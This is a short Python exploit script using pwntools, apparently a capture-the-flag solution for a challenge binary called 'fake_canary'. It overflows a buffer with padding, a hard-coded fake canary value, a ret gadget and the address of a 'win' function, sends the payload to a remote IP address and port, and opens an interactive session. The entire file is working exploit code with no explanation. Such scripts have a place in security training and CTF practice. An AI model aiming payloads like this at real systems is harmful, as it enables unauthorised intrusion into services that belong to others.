from pwn import *

elf = ELF("./fake_canary")
rop = ROP(elf)

#conn = process("./fake_canary")
conn = remote("143.244.152.111", 42002)

conn.recvuntil("?\n")

ret = rop.find_gadget(["pop rdi", "ret"])[0]

payload = b'A'*40
payload += p64(0xdeadbeef)
payload += b'A'*8
payload += p64(rop.find_gadget(['ret'])[0])
payload += p64(elf.symbols['win'])

conn.sendline(payload)
conn.interactive()
